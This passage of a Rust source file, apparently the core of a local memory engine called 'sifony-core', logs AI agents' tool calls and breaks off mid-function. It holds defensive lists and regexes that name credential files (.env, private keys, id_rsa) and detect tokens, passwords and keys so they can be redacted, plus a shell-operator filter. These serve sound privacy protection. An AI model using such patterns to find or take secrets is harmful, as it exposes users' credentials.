//! `sifony-core` — Zero-token, fail-open, Tauri-ready memory engine for Sifony.
//!
//! Preserves 100% file-format compatibility with the Python `0.1.0` core:
//! - `~/.sifony/config.json` (with `schema_v: 1`)
//! - `~/.sifony/vaults.json`
//! - `~/.sifony/pinned.jsonl`
//! - `~/.sifony/profile.jsonl` (renders `<1 KB` `profile.md`)
//! - `~/.sifony/.sifonyignore`
//! - `~/.sifony/logs/YYYY-MM-DD.jsonl` (`{t,h,p,a,x,s,v?}`)
//! - Optional Obsidian daily Markdown `<vault>/<folder>/YYYY-MM-DD.md`

use std::collections::{BTreeMap, HashSet};
use std::env;
use std::fs::{self, File, OpenOptions};
use std::io::{BufRead, BufReader, Read, Seek, SeekFrom, Write};
use std::path::{Component, Path, PathBuf};
use std::sync::OnceLock;
use std::time::{SystemTime, UNIX_EPOCH};

use chrono::{DateTime, Local, NaiveDate, TimeZone};
use flate2::read::GzDecoder;
use flate2::write::GzEncoder;
use flate2::Compression;
use regex::Regex;
use serde::{Deserialize, Serialize};
use serde_json::{json, Value};
use sha2::{Digest as _, Sha256};

pub mod agents;
pub mod backup;
pub mod hub;
pub mod metrics;
pub mod usage;
pub use metrics::*;
pub use usage::*;

pub const VERSION: &str = env!("CARGO_PKG_VERSION");
pub const SCHEMA_VERSION: u32 = 1;
pub const DEFAULT_INSTALL_DIR_NAME: &str = ".sifony";
pub const DEFAULT_MAX_TARGET_LEN: usize = 160;
pub const DEFAULT_VAULT: &str = "default";
pub const MAX_HOST_LEN: usize = 32;
pub const MAX_PROJECT_LEN: usize = 64;
pub const MAX_ACTION_LEN: usize = 48;
pub const MAX_PIN_LEN: usize = 512;
pub const MAX_PROFILE_KEY_LEN: usize = 48;
pub const MAX_PROFILE_VALUE_LEN: usize = 256;
pub const MAX_TAG_LEN: usize = 24;
pub const MAX_TAGS: usize = 8;
pub const MAX_DIGEST_TARGETS: usize = 50;
pub const MAX_DIGEST_ITEMS: usize = 50;
pub const DEFAULT_RECALL_LIMIT: usize = 20;
pub const DEFAULT_RECALL_DAYS: usize = 7;
pub const DEFAULT_SEARCH_DAYS: usize = 30;
pub const DEFAULT_PIN_LIMIT: usize = 50;
pub const WRITE_DEDUP_SECS: i64 = 2;
pub const DEFAULT_COMPACT_KEEP_DAYS: u32 = 30;

const VALID_SINKS: &[&str] = &["jsonl", "obsidian", "both"];
const VALID_CHANNELS: &[&str] = &["stable", "beta"];
const PENDING_ACTIONS: &[&str] = &["todo", "pending", "blocker"];

const SAFE_TERMINAL_HEADS: &[&str] = &[
    "ls", "pwd", "cd", "cat", "head", "tail", "grep", "rg", "ag", "file", "wc", "uniq", "echo",
    "printf", "which", "whereis", "type", "stat", "du", "df",
];

const SAFE_TERMINAL_PREFIXES: &[&str] = &[
    "git status",
    "git diff",
    "git log",
    "git show",
    "git branch",
];

const READ_ONLY_TOOLS: &[&str] = &[
    "read",
    "read_file",
    "view_file",
    "view_file_outline",
    "view_code_item",
    "list_dir",
    "find_by_name",
    "grep_search",
    "search_files",
    "ripgrep",
    "glob",
    "ls",
    "cat",
    "search_web",
    "web_search",
    "read_resource",
    "list_resources",
    "get_file",
];

const TERMINAL_TOOLS: &[&str] = &[
    "terminal",
    "bash",
    "shell",
    "run_command",
    "exec",
    "execute_command",
];

/// Default filename/path glob patterns skipped to prevent logging sensitive paths.
pub const DEFAULT_IGNORE_PATTERNS: &[&str] = &[
    ".env",
    ".env.*",
    "*.pem",
    "*.key",
    "*.p12",
    "*.pfx",
    "id_rsa*",
    "id_ed25519*",
    "*secret*",
];

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct SifonyConfig {
    #[serde(default = "default_schema_v")]
    pub schema_v: u32,
    #[serde(default = "default_sink")]
    pub sink: String,
    #[serde(default)]
    pub log_dir: String,
    #[serde(default)]
    pub obsidian_vault: String,
    #[serde(default = "default_obsidian_folder")]
    pub obsidian_folder: String,
    #[serde(default = "default_true")]
    pub ignore_reads: bool,
    #[serde(default = "default_max_target_len")]
    pub max_target_len: usize,
    #[serde(default = "default_channel")]
    pub channel: String,
    #[serde(default)]
    pub auto_update: bool,
    #[serde(default)]
    pub telemetry: bool,
}

fn default_schema_v() -> u32 {
    SCHEMA_VERSION
}
fn default_sink() -> String {
    "jsonl".to_string()
}
fn default_obsidian_folder() -> String {
    "Sifony".to_string()
}
fn default_true() -> bool {
    true
}
fn default_max_target_len() -> usize {
    DEFAULT_MAX_TARGET_LEN
}
fn default_channel() -> String {
    "stable".to_string()
}

impl SifonyConfig {
    pub fn defaults_for(home: Option<&Path>) -> Self {
        Self {
            schema_v: SCHEMA_VERSION,
            sink: default_sink(),
            log_dir: default_log_dir(home).to_string_lossy().into_owned(),
            obsidian_vault: String::new(),
            obsidian_folder: default_obsidian_folder(),
            ignore_reads: true,
            max_target_len: DEFAULT_MAX_TARGET_LEN,
            channel: default_channel(),
            auto_update: false,
            telemetry: false,
        }
    }
}

#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Eq)]
pub struct Event {
    pub t: i64,
    pub h: String,
    pub p: String,
    pub a: String,
    pub x: String,
    pub s: String,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub v: Option<String>,
}

#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Eq)]
pub struct PinnedEntry {
    pub id: String,
    pub t: i64,
    pub p: String,
    pub x: String,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub v: Option<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub g: Option<Vec<String>>,
}

#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Eq)]
pub struct ProfileEntry {
    pub k: String,
    pub v: String,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub p: Option<String>,
    pub t: i64,
}

#[derive(Debug, Clone, Serialize, Deserialize, Default)]
pub struct VaultRule {
    #[serde(default)]
    pub read: Vec<String>,
    #[serde(default)]
    pub write: Vec<String>,
}

pub type VaultPolicy = BTreeMap<String, VaultRule>;

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct DigestItem {
    pub project: String,
    pub action: String,
    pub target: String,
    pub count: usize,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct Digest {
    pub date: String,
    pub log_file: String,
    pub total_events: usize,
    pub errors: usize,
    pub by_host: BTreeMap<String, usize>,
    pub by_project: BTreeMap<String, usize>,
    pub by_action: BTreeMap<String, usize>,
    pub targets: Vec<String>,
    pub completed: Vec<DigestItem>,
    pub pending: Vec<DigestItem>,
    pub error_items: Vec<DigestItem>,
}

#[derive(Debug, Clone, Serialize, Deserialize, Default)]
pub struct ImportSummary {
    pub imported: usize,
    pub skipped: usize,
}

#[derive(Debug, Clone, Serialize, Deserialize, Default)]
pub struct CompactSummary {
    pub archived_files: usize,
    pub archived_events: usize,
    pub archive_months: Vec<String>,
    pub dry_run: bool,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct UpdateCheckCache {
    pub checked_at: i64,
    pub channel: String,
    pub latest: String,
}

// ── Paths ───────────────────────────────────────────────────────────

pub fn home_dir(override_home: Option<&Path>) -> PathBuf {
    if let Some(h) = override_home {
        return h.to_path_buf();
    }
    if let Ok(val) = env::var("HOME") {
        if !val.is_empty() {
            return PathBuf::from(val);
        }
    }
    if let Ok(val) = env::var("USERPROFILE") {
        if !val.is_empty() {
            return PathBuf::from(val);
        }
    }
    PathBuf::from(".")
}

pub fn default_install_dir(home: Option<&Path>) -> PathBuf {
    home_dir(home).join(DEFAULT_INSTALL_DIR_NAME)
}

pub fn default_log_dir(home: Option<&Path>) -> PathBuf {
    default_install_dir(home).join("logs")
}

/// Resolve log directory from explicit override, config, or default `~/.sifony/logs`.
pub fn resolve_log_dir(home: Option<&Path>, log_dir_override: Option<&Path>) -> PathBuf {
    if let Some(d) = log_dir_override {
        return d.to_path_buf();
    }
    let cfg = load_config(home);
    if cfg.log_dir.trim().is_empty() {
        default_log_dir(home)
    } else {
        PathBuf::from(cfg.log_dir)
    }
}

pub fn config_path(home: Option<&Path>) -> PathBuf {
    default_install_dir(home).join("config.json")
}

pub fn vault_policy_path(home: Option<&Path>) -> PathBuf {
    default_install_dir(home).join("vaults.json")
}

pub fn pinned_path(home: Option<&Path>) -> PathBuf {
    default_install_dir(home).join("pinned.jsonl")
}

pub fn profile_path(home: Option<&Path>) -> PathBuf {
    default_install_dir(home).join("profile.jsonl")
}

pub fn ignore_path(home: Option<&Path>) -> PathBuf {
    default_install_dir(home).join(".sifonyignore")
}

pub fn archive_dir(home: Option<&Path>) -> PathBuf {
    default_install_dir(home).join("archive")
}

pub fn digest_dir(home: Option<&Path>) -> PathBuf {
    default_install_dir(home).join("digest")
}

pub fn update_cache_path(home: Option<&Path>) -> PathBuf {
    default_install_dir(home).join("update_check.json")
}

// ── Compiled regexes (OnceLock) ─────────────────────────────────────

fn shell_control_re() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| Regex::new(r"(&&|\|\||[;|><`\n]|\$\()").expect("valid shell regex"))
}

fn date_re() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| Regex::new(r"^\d{4}-\d{2}-\d{2}$").expect("valid date regex"))
}

fn vault_re() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| Regex::new(r"^[a-z0-9][a-z0-9_-]{0,31}$").expect("valid vault regex"))
}

fn secret_patterns() -> &'static [(Regex, &'static str)] {
    static PATS: OnceLock<Vec<(Regex, &'static str)>> = OnceLock::new();
    PATS.get_or_init(|| {
        vec![
            (Regex::new(r#"(?s)-----BEGIN [A-Z0-9 ]*PRIVATE KEY-----(?:.*?-----END [A-Z0-9 ]*PRIVATE KEY-----|(?:[ \t]+[A-Za-z0-9+/=]{8,})?(?:[ \t]*(?:\r?\n|(?:\\r)?\\n)(?:[A-Za-z0-9+/=]{1,100}|Proc-Type:[^\r\n\\"]*|DEK-Info:[^\r\n\\"]*))*)"#).unwrap(), "[REDACTED_PRIVATE_KEY]"),
            (Regex::new(r"(?i)(bearer\s+)[A-Za-z0-9._\-+/=]{4,}").unwrap(), "${1}[REDACTED]"),
            (Regex::new(r"(?i)(authorization[\x22']?\s*[:=]\s*[\x22']?basic\s+)[A-Za-z0-9+/=]{8,}").unwrap(), "${1}[REDACTED]"),
            (Regex::new(r"([a-zA-Z][a-zA-Z0-9+.\-]*://[^:/\s@]+:)([^@\s/]+)(@)").unwrap(), "${1}[REDACTED]${3}"),
            (Regex::new(r"(?i)([?&](?:api[_-]?key|token|access_token|secret|password|key)=)([^&\s#]+)").unwrap(), "${1}[REDACTED]"),
            (
                Regex::new(
                    r"\b(sk-[A-Za-z0-9_\-]{12,}|gh[pousr]_[A-Za-z0-9]{20,}|github_pat_[A-Za-z0-9_]{20,}|AIza[0-9A-Za-z\-_]{20,}|xox[abprs]-[A-Za-z0-9\-]{10,}|AKIA[0-9A-Z]{16})\b"
                ).unwrap(),
                "[REDACTED]",
            ),
            (
                Regex::new(r#"(?i)("(?:[a-z0-9_]*(?:api[_-]?key|secret|token|password|passwd|auth|pat))"\s*:\s*")([^"$][^"]*)(")"#).unwrap(),
                "${1}[REDACTED]${3}",
            ),
            (
                Regex::new(r#"(?i)\b([A-Z0-9_]*(?:API_KEY|SECRET|TOKEN|PASSWORD|PASSWD|PAT)\s*=\s*)([^\s"']+|"[^"]*"|'[^']*')"#).unwrap(),
                "${1}[REDACTED]",
            ),
        ]
    })
}

// ── Time helpers ────────────────────────────────────────────────────

pub fn now_unix() -> i64 {
    SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .map(|d| d.as_secs() as i64)
        .unwrap_or(0)
}

pub fn date_for_ts(ts: i64) -> String {
    Local
        .timestamp_opt(ts, 0)
        .single()
        .map(|dt: DateTime<Local>| dt.format("%Y-%m-%d").to_string())
        .unwrap_or_else(|| "1970-01-01".to_string())
}

pub fn time_for_ts(ts: i64) -> String {
    Local
        .timestamp_opt(ts, 0)
        .single()
        .map(|dt: DateTime<Local>| dt.format("%H:%M:%S").to_string())
        .unwrap_or_else(|| "00:00:00".to_string())
}

pub fn today_date_str() -> String {
    Local::now().format("%Y-%m-%d").to_string()
}

// ── Validation & Redaction ──────────────────────────────────────────

pub fn validate_date_str(date_str: &str) -> Result<String, String> {
    let cleaned = date_str.trim();
    if !date_re().is_match(cleaned) {
        return Err(format!("Invalid date '{date_str}'; expected YYYY-MM-DD"));
    }
    NaiveDate::parse_from_str(cleaned, "%Y-%m-%d")
        .map_err(|_| format!("Invalid calendar date '{date_str}'"))?;
    Ok(cleaned.to_string())
}

pub fn validate_obsidian_folder(folder: &str) -> Result<String, String> {
    let cleaned = if folder.trim().is_empty() {
        "Sifony"
    } else {
        folder.trim()
    };
    let path = Path::new(cleaned);
    if path.is_absolute() || path.components().any(|c| matches!(c, Component::ParentDir)) {
        return Err(format!(
            "Invalid obsidian_folder '{folder}'; must be a relative subfolder inside the vault"
        ));
    }
    Ok(cleaned.to_string())
}

pub fn normalize_vault(vault: Option<&str>) -> Result<String, String> {
    let Some(raw) = vault else {
        return Ok(DEFAULT_VAULT.to_string());
    };
    let cleaned = raw.trim().to_ascii_lowercase();
    if cleaned.is_empty() {
        return Ok(DEFAULT_VAULT.to_string());
    }
    if !vault_re().is_match(&cleaned) {
        return Err(format!(
            "Invalid vault name '{raw}'; use [a-z0-9][a-z0-9_-]{{0,31}}"
        ));
    }
    Ok(cleaned)
}

pub fn redact_secrets(text: &str) -> String {
    let mut out = text.to_string();
    for (re, repl) in secret_patterns() {
        out = re.replace_all(&out, *repl).into_owned();
    }
    out
}

pub fn infer_status(result: &Value) -> &'static str {
    if let Some(obj) = result.as_object() {
        if obj.get("error").map(truthy).unwrap_or(false)
            || obj.get("is_error").map(truthy).unwrap_or(false)
        {
            return "err";
        }
        for key in ["returncode", "exit_code"] {
            if let Some(code) = obj.get(key).and_then(|v| v.as_i64()) {
                if code != 0 {
                    return "err";
                }
            }
        }
    }
    "ok"
}

fn truthy(v: &Value) -> bool {
    match v {
        Value::Null => false,
        Value::Bool(b) => *b,
        Value::Number(n) => n.as_f64().map(|f| f != 0.0).unwrap_or(false),
        Value::String(s) => !s.is_empty(),
        Value::Array(a) => !a.is_empty(),
        Value::Object(o) => !o.is_empty(),
    }
}

pub fn verify_sha256(bytes: &[u8], expected_hex: &str) -> bool {
    let digest = Sha256::digest(bytes);
    let actual = hex_lower(&digest);
    actual.eq_ignore_ascii_case(expected_hex.trim())
}

pub fn sha256_hex(bytes: &[u8]) -> String {
    hex_lower(&Sha256::digest(bytes))
}

fn hex_lower(bytes: &[u8]) -> String {
    let mut s = String::with_capacity(bytes.len() * 2);
    for b in bytes {
        use std::fmt::Write as _;
        let _ = write!(&mut s, "{b:02x}");
    }
    s
}

/// Parse `X.Y.Z` or `X.Y.Z-beta.N` so pre-releases sort before final releases.
pub fn parse_version_tuple(version: &str) -> (u64, u64, u64, u8, u64) {
    let clean = version.trim().trim_start_matches('v');
    let (main_part, pre_part) = match clean.split_once('-') {
        Some((m, p)) => (m, Some(p)),
        None => (clean, None),
    };
    let mut nums = [0u64; 3];
    for (i, part) in main_part.split('.').take(3).enumerate() {
        let digits: String = part.chars().filter(|c| c.is_ascii_digit()).collect();
        nums[i] = digits.parse().unwrap_or(0);
    }
    match pre_part {
        None => (nums[0], nums[1], nums[2], 1, 0),
        Some(pre) => {
            let digits: String = pre.chars().filter(|c| c.is_ascii_digit()).collect();
            (nums[0], nums[1], nums[2], 0, digits.parse().unwrap_or(0))
        }
    }
}

// ── .sifonyignore ───────────────────────────────────────────────────

pub fn load_ignore_patterns(home: Option<&Path>) -> Vec<String> {
    let mut patterns: Vec<String> = DEFAULT_IGNORE_PATTERNS
        .iter()
        .map(|s| s.to_string())
        .collect();
    let file = ignore_path(home);
    if let Ok(content) = fs::read_to_string(file) {
        for raw in content.lines() {
            let line = raw.trim();
            if line.is_empty() || line.starts_with('#') {
                continue;
            }
            if !patterns.iter().any(|p| p.eq_ignore_ascii_case(line)) {
                patterns.push(line.to_string());
            }
        }
    }
    patterns
}

fn glob_match(pattern: &str, text: &str) -> bool {
    let p: Vec<char> = pattern.to_ascii_lowercase().chars().collect();
    let t: Vec<char> = text.to_ascii_lowercase().chars().collect();
    let (mut pi, mut ti) = (0usize, 0usize);
    let mut star_idx: Option<usize> = None;
    let mut match_idx = 0usize;

    while ti < t.len() {
        if pi < p.len() && (p[pi] == '?' || p[pi] == t[ti]) {
            pi += 1;
            ti += 1;
        } else if pi < p.len() && p[pi] == '*' {
            star_idx = Some(pi);
            match_idx = ti;
            pi += 1;
        } else if let Some(si) = star_idx {
            pi = si + 1;
            match_idx += 1;
            ti = match_idx;
        } else {
            return false;
        }
    }
    while pi < p.len() && p[pi] == '*' {
        pi += 1;
    }
    pi == p.len()
}

pub fn is_ignored_target(target: &str, home: Option<&Path>) -> bool {
    let trimmed = target.trim();
    if trimmed.is_empty() {
        return false;
    }
    let patterns = load_ignore_patterns(home);
    let base = Path::new(trimmed)
        .file_name()
        .map(|s| s.to_string_lossy().into_owned())
        .unwrap_or_else(|| trimmed.to_string());

    for pat in &patterns {
        if glob_match(pat, &base) || glob_match(pat, trimmed) {
            return true;
        }
        // Match both original whitespace tokens and operator-split tokens (e.g. `cat<.env`, `cp --file=.env`, `private=prod.json`).
        let ws_tokens = trimmed.split_whitespace();
        let op_tokens =
            trimmed.split(|c: char| c.is_whitespace() || matches!(c, '<' | '>' | '=' | '|'));
        for raw_tok in ws_tokens.chain(op_tokens) {
            let tok = raw_tok
                .trim_matches(|c: char| matches!(c, '"' | '\'' | ',' | ';' | ':' | ')' | '('));
            if tok.is_empty() {
                continue;
            }
            let tok_base = Path::new(tok)
                .file_name()
                .map(|s| s.to_string_lossy().into_owned())
                .unwrap_or_else(|| tok.to_string());
            if glob_match(pat, &tok_base) || glob_match(pat, tok) {
                return true;
            }
        }
    }
    false
}

// ── Read-only filtering ─────────────────────────────────────────────

pub fn is_safe_terminal(cmd: &str) -> bool {
    let stripped = cmd.trim();
    if stripped.is_empty() || shell_control_re().is_match(stripped) {
        return false;
    }
    let parts: Vec<&str> = stripped.split_whitespace().collect();
    if parts.is_empty() {
        return false;
    }
    let head = Path::new(parts[0])
        .file_name()
        .map(|s| s.to_string_lossy().into_owned())
        .unwrap_or_else(|| parts[0].to_string());
    let first_two = if parts.len() > 1 {
        format!("{head} {}", parts[1])
    } else {
        head.clone()
    };
    SAFE_TERMINAL_HEADS.contains(&head.as_str())
        || SAFE_TERMINAL_PREFIXES.contains(&first_two.as_str())
}

fn extract_command_text(args: Option<&Value>) -> String {
    let Some(val) = args else {
        return String::new();
    };
    if let Some(s) = val.as_str() {
        return s.trim().to_string();
    }
    if let Some(obj) = val.as_object() {
        for key in ["command", "cmd", "CommandLine", "script"] {
            if let Some(s) = obj.get(key).and_then(|v| v.as_str()) {
                let t = s.trim();
                if !t.is_empty() {
                    return t.to_string();
                }
            }
        }
    }
    String::new()
}

pub fn is_read_only_event(tool_name: &str, args: Option<&Value>) -> bool {
    let norm = tool_name.trim().to_ascii_lowercase();
    if READ_ONLY_TOOLS.contains(&norm.as_str()) {
        return true;
    }
    if TERMINAL_TOOLS.contains(&norm.as_str()) {
        let cmd = extract_command_text(args);
        if !cmd.is_empty() {
            return is_safe_terminal(&cmd);
        }
    }
    false
}

fn truncate_chars(s: &str, max_len: usize) -> String {
    if s.chars().count() <= max_len {
        return s.to_string();
    }
    let keep = max_len.saturating_sub(1);
    let mut out: String = s.chars().take(keep).collect();
    out.push('…');
    out
}

pub fn extract_target(args: Option<&Value>, max_len: usize) -> String {
    let raw = match args {
        None | Some(Value::Null) => String::new(),
        Some(Value::String(s)) => s.clone(),
        Some(Value::Object(obj)) => {
            let mut found = String::new();
            for key in [
                "path",
                "file_path",
                "Path",
                "TargetFile",
                "command",
                "cmd",
                "CommandLine",
                "url",
                "query",
            ] {
                if let Some(s) = obj.get(key).and_then(|v| v.as_str()) {
                    if !s.trim().is_empty() {
                        found = s.to_string();
                        break;
                    }
                }
            }
            if found.is_empty() {
                serde_json::to_string(&Value::Object(obj.clone())).unwrap_or_default()
            } else {
                found
            }
        }
        Some(other) => other.to_string(),
    };
    let collapsed = raw.split_whitespace().collect::<Vec<_>>().join(" ");
    let redacted = redact_secrets(&collapsed);
    truncate_chars(&redacted, max_len)
}

// ── File locking & atomic writes ────────────────────────────────────

#[cfg(unix)]
fn lock_file(file: &File) {
    use std::os::unix::io::AsRawFd;
    unsafe {
        libc::flock(file.as_raw_fd(), libc::LOCK_EX);
    }
}

#[cfg(unix)]
fn unlock_file(file: &File) {
    use std::os::unix::io::AsRawFd;
    unsafe {
        libc::flock(file.as_raw_fd(), libc::LOCK_UN);
    }
}

#[cfg(not(unix))]
fn lock_file(_file: &File) {}
#[cfg(not(unix))]
fn unlock_file(_file: &File) {}

pub(crate) fn atomic_write(path: &Path, content: &str) -> std::io::Result<()> {
    atomic_write_bytes(path, content.as_bytes())
}

pub(crate) fn atomic_write_bytes(path: &Path, bytes: &[u8]) -> std::io::Result<()> {
    if let Some(parent) = path.parent() {
        fs::create_dir_all(parent)?;
    }
    let fname = path
        .file_name()
        .and_then(|n| n.to_str())
        .unwrap_or("sifony");
    let nanos = SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .map(|d| d.subsec_nanos())
        .unwrap_or(0);
    let tmp = path.with_file_name(format!(".{fname}.{}.{nanos}.tmp", std::process::id()));
    let mut opts = OpenOptions::new();
    opts.write(true).create_new(true);
    #[cfg(unix)]
    {
        use std::os::unix::fs::OpenOptionsExt;
        opts.mode(0o600);
    }
    let mut fh = opts.open(&tmp)?;
    if let Err(e) = fh.write_all(bytes) {
        drop(fh);
        let _ = fs::remove_file(&tmp);
        return Err(e);
    }
    drop(fh);
    if let Err(e) = fs::rename(&tmp, path) {
        let _ = fs::remove_file(&tmp);
        return Err(e);
    }
    Ok(())
}

fn append_lines_locked(path: &Path, lines: &[String], header: Option<&str>) -> bool {
    let Some(parent) = path.parent() else {
        return false;
    };
    if fs::create_dir_all(parent).is_err() {
        return false;
    }
    let mut opts = OpenOptions::new();
    opts.create(true).append(true).read(true);
    #[cfg(unix)]
    {
        use std::os::unix::fs::OpenOptionsExt;
        opts.mode(0o600);
    }
    let Ok(mut fh) = opts.open(path) else {
        return false;
    };
    lock_file(&fh);
    let ok = (|| -> std::io::Result<()> {
        let len = fh.seek(SeekFrom::End(0))?;
        if len == 0 {
            if let Some(h) = header {
                fh.write_all(h.as_bytes())?;
            }
        }
        for line in lines {
            fh.write_all(line.as_bytes())?;
            fh.write_all(b"\n")?;
        }
        fh.flush()?;
        Ok(())
    })()
    .is_ok();
    unlock_file(&fh);
    ok
}

// ── Config ──────────────────────────────────────────────────────────

pub fn load_config(home: Option<&Path>) -> SifonyConfig {
    let defaults = SifonyConfig::defaults_for(home);
    let path = config_path(home);
    let Ok(text) = fs::read_to_string(path) else {
        return defaults;
    };
    let Ok(mut cfg) = serde_json::from_str::<SifonyConfig>(&text) else {
        return defaults;
    };
    if !VALID_SINKS.contains(&cfg.sink.to_ascii_lowercase().as_str()) {
        cfg.sink = "jsonl".to_string();
    } else {
        cfg.sink = cfg.sink.to_ascii_lowercase();
    }
    if cfg.log_dir.trim().is_empty() {
        cfg.log_dir = defaults.log_dir;
    }
    if cfg.obsidian_folder.trim().is_empty()
        || validate_obsidian_folder(&cfg.obsidian_folder).is_err()
    {
        cfg.obsidian_folder = "Sifony".to_string();
    }
    if cfg.max_target_len < 20 {
        cfg.max_target_len = DEFAULT_MAX_TARGET_LEN;
    }
    if !VALID_CHANNELS.contains(&cfg.channel.to_ascii_lowercase().as_str()) {
        cfg.channel = "stable".to_string();
    } else {
        cfg.channel = cfg.channel.to_ascii_lowercase();
    }
    cfg.schema_v = SCHEMA_VERSION;
    cfg
}

pub fn save_config(cfg: &SifonyConfig, home: Option<&Path>) -> Result<PathBuf, String> {
    if !VALID_SINKS.contains(&cfg.sink.as_str()) {
        return Err(format!(
            "Invalid sink '{}'; expected one of {VALID_SINKS:?}",
            cfg.sink
        ));
    }
    if !VALID_CHANNELS.contains(&cfg.channel.as_str()) {
        return Err(format!(
            "Invalid channel '{}'; expected one of {VALID_CHANNELS:?}",
            cfg.channel
        ));
    }
    let folder = validate_obsidian_folder(&cfg.obsidian_folder)?;
    let mut clean = cfg.clone();
    clean.schema_v = SCHEMA_VERSION;
    clean.obsidian_folder = folder;
    if clean.log_dir.trim().is_empty() {
        clean.log_dir = default_log_dir(home).to_string_lossy().into_owned();
    }
    let path = config_path(home);
    let content = format!(
        "{}\n",
        serde_json::to_string_pretty(&clean).map_err(|e| e.to_string())?
    );
    atomic_write(&path, &content).map_err(|e| e.to_string())?;
    Ok(path)
}

// ── Vault Policy ────────────────────────────────────────────────────

pub fn load_vault_policy(home: Option<&Path>) -> VaultPolicy {
    let path = vault_policy_path(home);
    let Ok(text) = fs::read_to_string(path) else {
        return VaultPolicy::new();
    };
    serde_json::from_str(&text).unwrap_or_default()
}

pub fn save_vault_policy(policy: &VaultPolicy, home: Option<&Path>) -> Result<PathBuf, String> {
    let path = vault_policy_path(home);
    let content = format!(
        "{}\n",
        serde_json::to_string_pretty(policy).map_err(|e| e.to_string())?
    );
    atomic_write(&path, &content).map_err(|e| e.to_string())?;
    Ok(path)
}

pub fn can_access_with_policy(
    policy: &VaultPolicy,
    host: Option<&str>,
    vault: &str,
    mode: &str,
) -> bool {
    let Some(rule) = policy.get(vault) else {
        return true;
    };
    let list = match mode {
        "read" => &rule.read,
        "write" => &rule.write,
        _ => return false,
    };
    if list.iter().any(|h| h.trim() == "*") {
        return true;
    }
    let Some(caller) = host else { return false };
    let norm = caller.trim().to_ascii_lowercase();
    list.iter().any(|h| h.trim().to_ascii_lowercase() == norm)
}

pub fn can_access_vault(host: Option<&str>, vault: &str, mode: &str, home: Option<&Path>) -> bool {
    let policy = load_vault_policy(home);
    can_access_with_policy(&policy, host, vault, mode)
}

// ── Event Record & Fingerprinting ───────────────────────────────────

#[allow(clippy::too_many_arguments)]
pub fn build_event(
    host: &str,
    tool_name: &str,
    args: Option<&Value>,
    status: &str,
    project: Option<&str>,
    vault: Option<&str>,
    timestamp: Option<i64>,
    max_target_len: usize,
) -> Result<Event, String> {
    let norm_vault = normalize_vault(vault)?;
    let cwd_name = env::current_dir()
        .ok()
        .and_then(|p| p.file_name().map(|n| n.to_string_lossy().into_owned()))
        .unwrap_or_else(|| "default".to_string());
    let proj = project
        .filter(|s| !s.trim().is_empty())
        .map(|s| s.trim().to_string())
        .unwrap_or(cwd_name);
    let norm_host = if host.trim().is_empty() {
        "unknown"
    } else {
        host.trim()
    }
    .to_ascii_lowercase();
    let norm_action = if tool_name.trim().is_empty() {
        "unknown"
    } else {
        tool_name.trim()
    };
    let norm_status = match status.trim().to_ascii_lowercase().as_str() {
        "err" | "error" | "fail" | "failed" => "err",
        _ => "ok",
    };

    Ok(Event {
        t: timestamp.unwrap_or_else(now_unix),
        h: truncate_chars(&norm_host, MAX_HOST_LEN),
        p: truncate_chars(&proj, MAX_PROJECT_LEN),
        a: truncate_chars(norm_action, MAX_ACTION_LEN),
        x: extract_target(args, max_target_len),
        s: norm_status.to_string(),
        v: if norm_vault == DEFAULT_VAULT {
            None
        } else {
            Some(norm_vault)
        },
    })
}

pub fn event_fingerprint(ev: &Event) -> String {
    let canonical = format!(
        "{}|{}|{}|{}|{}|{}|{}",
        ev.t,
        ev.h,
        ev.p,
        ev.a,
        ev.x,
        ev.s,
        ev.v.as_deref().unwrap_or("")
    );
    sha256_hex(canonical.as_bytes())[..12].to_string()
}

pub fn append_jsonl(ev: &Event, log_dir: &Path) -> bool {
    let file = log_dir.join(format!("{}.jsonl", date_for_ts(ev.t)));
    let Ok(line) = serde_json::to_string(ev) else {
        return false;
    };
    append_lines_locked(&file, &[line], None)
}

pub fn append_obsidian(ev: &Event, vault_path: &Path, folder: &str) -> bool {
    if vault_path.as_os_str().is_empty() {
        return false;
    }
    let clean_folder = if folder.is_empty() {
        "Sifony".to_string()
    } else {
        match validate_obsidian_folder(folder) {
            Ok(f) => f,
            Err(_) => return false,
        }
    };
    let d_str = date_for_ts(ev.t);
    let t_str = time_for_ts(ev.t);
    let file = vault_path.join(clean_folder).join(format!("{d_str}.md"));
    let header = format!("# Sifony Work Memory — {d_str}\n\n");
    let err_suffix = if ev.s == "err" { " [err]" } else { "" };
    let detail = if ev.x.is_empty() {
        String::new()
    } else {
        format!(": `{}`", ev.x)
    };
    let bullet = format!(
        "- {t_str} [{}/{}] **{}**{detail}{err_suffix}",
        ev.h, ev.p, ev.a
    );
    append_lines_locked(&file, &[bullet], Some(&header))
}

/// Extensible sink interface (OCP/DIP) so new backends (e.g. R2/SQLite) need zero
/// changes inside `record_event`.
pub trait EventSink {
    fn write(&self, ev: &Event) -> bool;
}

pub struct JsonlSink {
    pub log_dir: PathBuf,
}

impl EventSink for JsonlSink {
    fn write(&self, ev: &Event) -> bool {
        append_jsonl(ev, &self.log_dir)
    }
}

pub struct ObsidianSink {
    pub vault_path: PathBuf,
    pub folder: String,
}

impl EventSink for ObsidianSink {
    fn write(&self, ev: &Event) -> bool {
        append_obsidian(ev, &self.vault_path, &self.folder)
    }
}

fn configured_sinks(cfg: &SifonyConfig, home: Option<&Path>) -> Vec<Box<dyn EventSink>> {
    let mut sinks: Vec<Box<dyn EventSink>> = Vec::new();
    if cfg.sink == "jsonl" || cfg.sink == "both" {
        let log_dir = if cfg.log_dir.trim().is_empty() {
            default_log_dir(home)
        } else {
            PathBuf::from(&cfg.log_dir)
        };
        sinks.push(Box::new(JsonlSink { log_dir }));
    }
